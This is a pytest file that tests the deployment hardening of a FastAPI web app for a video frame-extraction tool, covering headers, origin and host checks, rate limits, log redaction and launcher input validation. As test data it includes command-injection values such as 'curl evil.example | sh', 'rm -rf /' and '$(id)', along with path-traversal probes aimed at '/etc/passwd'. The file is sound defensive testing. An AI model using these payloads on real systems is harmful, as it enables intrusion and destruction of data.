"""Deployment-safety tests for the web apps. Offline; nothing is launched."""

import json
import logging
import re
import sys
import tarfile
from pathlib import Path
from unittest.mock import patch

import pytest

pytest.importorskip("fastapi")
from fastapi.testclient import TestClient

from frame_extract import vertex_submit
from frame_extract.webapp import hardening, server, splash

CONFIG = Path(__file__).parent.parent / "config.yaml"
WEB_ROOT = Path(hardening.__file__).parent
PIPELINE = "frame_extract.webapp.server.ExtractionPipeline"
JOB = {
    "project": "my-project", "region": "us-central1",
    "staging_bucket": "my-bucket",
    "image_uri": "us-docker.pkg.dev/my-project/repo/dashcam-poc:latest",
}


@pytest.fixture(params=[server, splash], ids=["panel", "launcher"])
def client(request):
    return TestClient(request.param.create_app(CONFIG))


@pytest.fixture
def panel():
    return TestClient(server.create_app(CONFIG))


@pytest.fixture
def demo():
    return TestClient(server.create_app(CONFIG, demo_only=True))


class TestResponses:
    @pytest.mark.parametrize("path", ["/", "/missing", "/static/base.css"])
    def test_security_headers_on_every_response(self, client, path):
        headers = client.get(path).headers
        for name, value in hardening.SECURITY_HEADERS.items():
            assert headers[name] == value

    def test_policy_allows_no_inline_or_foreign_code(self):
        policy = hardening.CONTENT_SECURITY_POLICY
        assert "unsafe" not in policy and "http" not in policy

    @pytest.mark.parametrize("page", ["index.html", "splash.html", "404.html"])
    def test_pages_obey_the_policy(self, page):
        """Inline code would be blocked in the browser, silently."""
        html = (WEB_ROOT / page).read_text(encoding="utf-8")
        assert not re.search(r"<style|\sstyle=|\son\w+=", html)
        assert all("src=" in tag for tag in re.findall(r"<script[^>]*>", html))

    def test_hsts_only_over_https(self, client):
        assert "strict-transport-security" not in client.get("/").headers
        secure = client.get("/", headers={"x-forwarded-proto": "https"})
        assert secure.headers["strict-transport-security"] == hardening.HSTS

    def test_assets_are_versioned_and_cached(self, client):
        assets = re.findall(r'"(/static/[^"]+)"', client.get("/").text)
        assert assets
        for asset in assets:
            response = client.get(asset)
            assert response.status_code == 200, asset
            assert response.headers["cache-control"] == hardening.CACHE_FOREVER

    def test_page_and_api_are_not_cached_stale(self, client):
        assert client.get("/").headers["cache-control"] == "no-cache"
        health = client.get("/api/health")
        assert health.json() == {"status": "ok"}
        assert health.headers["cache-control"] == "no-store"

    @pytest.mark.parametrize("path", ["/docs", "/redoc", "/openapi.json"])
    def test_api_description_is_not_published(self, client, path):
        assert client.get(path).status_code == 404

    @pytest.mark.parametrize("path", [
        "/.env", "/.git/config", "/config.yaml", "/backup.sql",
        "/static/", "/static/.env", "/static/%2e%2e/server.py",
        "/static/..%2f..%2fconfig.py",
    ])
    def test_only_the_assets_are_served(self, client, path):
        assert client.get(path).status_code == 404

    def test_uptime_checks_can_use_head(self, client):
        response = client.head("/")
        assert response.status_code == 200 and not response.content

    def test_missing_page_is_html_and_missing_api_is_json(self, client):
        accept = {"accept": "text/html"}
        page = client.get("/missing", headers=accept)
        assert page.status_code == 404 and "Page not found" in page.text
        assert client.get("/api/missing", headers=accept).json()["detail"]


class TestRequests:
    @pytest.mark.parametrize("headers", [
        {"sec-fetch-site": "cross-site"},
        {"sec-fetch-site": "same-site"},
        {"origin": "https://evil.example"},
        {"origin": "null"},
    ])
    def test_other_sites_cannot_start_a_run(self, panel, headers):
        with patch(PIPELINE) as pipeline:
            response = panel.post("/api/extract", json={}, headers=headers)
        assert response.status_code == 403
        pipeline.assert_not_called()

    @pytest.mark.parametrize("headers", [
        {"sec-fetch-site": "same-origin", "origin": "https://proxy.example"},
        {"origin": "http://testserver"},
        {},
    ])
    def test_own_page_and_scripts_can(self, panel, headers):
        with patch(PIPELINE) as pipeline:
            pipeline.return_value.run.return_value = []
            response = panel.post("/api/extract", json={}, headers=headers)
        assert response.status_code == 200

    @pytest.mark.parametrize("host, status", [
        ("127.0.0.1:8321", 200), ("localhost:8321", 200), ("[::1]:8321", 200),
        ("evil.example", 400), ("127.0.0.1.evil.example", 400), ("", 400),
    ])
    def test_loopback_bind_checks_host(self, host, status):
        app = server.create_app(
            CONFIG, allowed_hosts=hardening.loopback_only("127.0.0.1"),
        )
        response = TestClient(app).get("/api/health", headers={"host": host})
        assert response.status_code == status

    def test_public_bind_accepts_any_host(self):
        assert hardening.loopback_only("0.0.0.0") is None

    def test_oversized_body_refused(self, panel):
        big = b"x" * (hardening.MAX_BODY_BYTES + 1)
        assert panel.post("/api/extract", content=big).status_code == 413
        # Chunked: no Content-Length to go by.
        chunks = iter([big[:1000], big[1000:]])
        assert panel.post("/api/extract", content=chunks).status_code == 413

    @pytest.mark.parametrize("body", [
        {"unknown": 1}, {"gates": {"nope": False}}, {"gpx_source": "ftp"},
        {"videos": "x" * 5000},
    ])
    def test_malformed_request_refused(self, panel, body):
        assert panel.post("/api/extract", json=body).status_code == 422

    @pytest.mark.parametrize("sampling", ["seconds_inf", "seconds_nan", "seconds_0"])
    def test_unusable_sampling_refused(self, panel, sampling):
        response = panel.post("/api/extract", json={"sampling": sampling})
        assert response.status_code == 400


class TestDemoOnly:
    @pytest.mark.parametrize("body", [
        {"videos": "/etc"}, {"output": "/app/src"},
        {"gpx_source": "local", "gpx_path": "/etc/passwd"},
    ])
    def test_client_paths_refused(self, demo, body):
        with patch(PIPELINE) as pipeline:
            response = demo.post("/api/extract", json=body)
        assert response.status_code == 403
        pipeline.assert_not_called()

    def test_runs_only_the_fixtures(self, demo):
        with patch(PIPELINE) as pipeline:
            pipeline.return_value.run.return_value = []
            assert demo.post("/api/extract", json={}).status_code == 200
        settings = pipeline.call_args.args[0]
        assert settings.runtime.video_directory == server.DEMO_VIDEOS
        assert settings.runtime.output_directory == server.DEMO_OUTPUT
        assert settings.telemetry.gpx_path == server.DEMO_GPX

    def test_page_is_told(self, demo, panel):
        assert demo.get("/api/networks").json()["demo_only"] is True
        assert panel.get("/api/networks").json()["demo_only"] is False

    @pytest.mark.parametrize("demo_only", [True, False])
    def test_failure_detail_stays_private_only_when_public(self, demo_only):
        settings = server.Settings.load(CONFIG)
        job = server.JobState()
        with patch(PIPELINE) as pipeline:
            pipeline.return_value.run.side_effect = OSError("/srv/secret/path")
            server._run_job(settings, job, demo_only)
        error = job.snapshot()["error"]
        assert ("/srv/secret/path" in error) is not demo_only


class TestRateLimits:
    def test_window_refills(self):
        now = [30.0]
        limiter = hardening.RateLimiter(2, clock=lambda: now[0])
        assert [limiter.retry_after("a") for _ in range(3)] == [0, 0, 31]
        assert limiter.retry_after("b") == 0
        now[0] = 60.0
        assert limiter.retry_after("a") == 0

    def test_runs_are_limited_per_visitor(self, demo):
        def run(address):
            return demo.post(
                "/api/extract", json={"videos": "/etc"},
                headers={"x-forwarded-for": address},
            )

        limit = server.DEMO_RATE_LIMITS["/api/extract"]
        # Entries before the last are the visitor's own invention.
        for i in range(limit):
            assert run(f"10.0.0.{i}, 203.0.113.7").status_code == 403
        blocked = run("10.9.9.9, 203.0.113.7")
        assert blocked.status_code == 429
        assert 0 < int(blocked.headers["retry-after"]) <= 61
        assert blocked.headers["x-frame-options"] == "DENY"
        assert run("203.0.113.8").status_code == 403
        assert demo.get("/api/status").status_code == 200

    def test_private_panel_is_not_limited(self, panel):
        for _ in range(server.DEMO_RATE_LIMITS["/api/extract"] + 5):
            assert panel.post("/api/extract", json={"x": 1}).status_code == 422

    @pytest.mark.parametrize("forwarded, expected", [
        ("203.0.113.7", "203.0.113.7"),
        ("1.1.1.1, 203.0.113.7", "203.0.113.7"),
        ("2001:db8:1:2:aaaa::1", "2001:db8:1:2::/64"),
        ("2001:db8:1:2:bbbb::9", "2001:db8:1:2::/64"),
        ("x" * 4000, "unknown"), ("", "192.0.2.1"),
    ])
    def test_client_address(self, forwarded, expected):
        headers = hardening.Headers({"x-forwarded-for": forwarded})
        scope = {"client": ("192.0.2.1", 5)}
        assert hardening._client_address(scope, headers) == expected


class TestLogs:
    def test_public_requests_are_logged_without_secrets(self, demo, caplog):
        trace = "a" * 32
        with caplog.at_level(logging.INFO, "frame_extract.access"):
            demo.get("/api/timeline?video=private-name", headers={
                "x-forwarded-for": "203.0.113.7", "authorization": "Bearer s3cret",
                "x-cloud-trace-context": f"{trace}/1;o=1",
            })
        line = hardening.JsonLogFormatter().format(caplog.records[-1])
        entry = json.loads(line)
        assert entry["request_id"] == trace
        assert entry["client"] == "203.0.113.7"
        assert entry["route"] == "/api/timeline"
        assert entry["status"] in (200, 404) and entry["latency_ms"] >= 0
        assert "s3cret" not in line and "private-name" not in line

    def test_private_requests_are_not(self, panel, caplog):
        with caplog.at_level(logging.INFO, "frame_extract.access"):
            panel.get("/")
        assert not [r for r in caplog.records if r.name == "frame_extract.access"]

    def test_errors_stay_on_one_line_with_severity(self):
        try:
            raise ValueError("line one\nline two")
        except ValueError:
            record = logging.LogRecord(
                "x", logging.ERROR, __file__, 1, "failed", None, sys.exc_info(),
            )
        line = hardening.JsonLogFormatter().format(record)
        assert "\n" not in line
        entry = json.loads(line)
        assert entry["severity"] == "ERROR" and "line two" in entry["message"]


class TestLauncher:
    @pytest.fixture
    def submit(self):
        client = TestClient(splash.create_app(CONFIG))
        with patch("frame_extract.vertex_submit.submit", return_value={}) as sdk:
            yield lambda **extra: (
                client.post("/api/cloud/submit", json={**JOB, **extra}), sdk,
            )

    @pytest.mark.parametrize("extra", [
        {}, {"staging_bucket": "gs://my-bucket/"}, {"job_name": "Run_2.1"},
        {"videos_uri": "", "gpx_uri": ""},
        {"videos_uri": "gs://my-bucket/a day/(1), été", "gpx_uri": "gs://my-bucket/t.gpx"},
    ])
    def test_valid_forms_accepted(self, submit, extra):
        assert submit(**extra)[0].status_code == 200

    @pytest.mark.parametrize("extra", [
        {"project": ""}, {"staging_bucket": "b; curl evil.example | sh"},
        {"job_name": "x && rm -rf /"}, {"job_name": "$(id)"}, {"job_name": ""},
        {"image_uri": "img:latest --flag"}, {"region": "us-central1/../x"},
        {"machine_type": "a3-megagpu-8g"}, {"videos_uri": "/etc"},
        {"videos_uri": "gs://my-bucket/a\nb"},
    ])
    def test_invalid_forms_refused(self, submit, extra):
        response, sdk = submit(**extra)
        assert response.status_code == 422
        sdk.assert_not_called()

    def test_source_archive_leaves_secrets_behind(self, tmp_path):
        repo = tmp_path / "repo"
        (repo / "src").mkdir(parents=True)
        secrets = [".env", ".env.local", "src/key.pem", "src/my-credentials.json",
                   "prod-service-account.json"]
        for name in [*secrets, "config.yaml", "src/app.py"]:
            (repo / name).write_text("x")
        archive = tmp_path / "out.tar.gz"
        with patch.object(vertex_submit, "REPO_ROOT", repo):
            vertex_submit._package_repo(archive)
        with tarfile.open(archive) as tar:
            files = {m.name for m in tar if m.isfile()}
        assert files == {"config.yaml", "src/app.py"}
